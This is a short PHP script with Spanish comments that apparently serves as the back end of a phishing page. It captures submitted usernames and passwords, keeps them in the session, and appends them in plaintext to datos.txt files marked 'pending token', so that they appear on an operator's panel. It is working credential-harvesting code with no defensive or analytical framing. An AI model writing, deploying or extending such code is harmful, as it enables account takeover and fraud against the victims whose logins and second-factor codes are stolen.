<?php
session_start();

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $usuario = isset($_POST['usr']) ? $_POST['usr'] : 'No capturado';
    $clave = isset($_POST['pwd']) ? $_POST['pwd'] : 'No capturado';

    // Guardar en sesión
    $_SESSION['usuario'] = $usuario;
    $_SESSION['clave'] = $clave;

    // Crear el registro inicial para que aparezca en el panel de inmediato
    $registro = "Fecha: " . date("Y-m-d H:i:s") . " | Usuario/Cuenta: " . $usuario . " | Clave: " . $clave . " | Estado: Pendiente de Token\n";

    // Guardar en el archivo de texto
    @file_put_contents("/tmp/datos.txt", $registro, FILE_APPEND);
    @file_put_contents("datos.txt", $registro, FILE_APPEND);

    echo "OK";
    exit();
}
?>
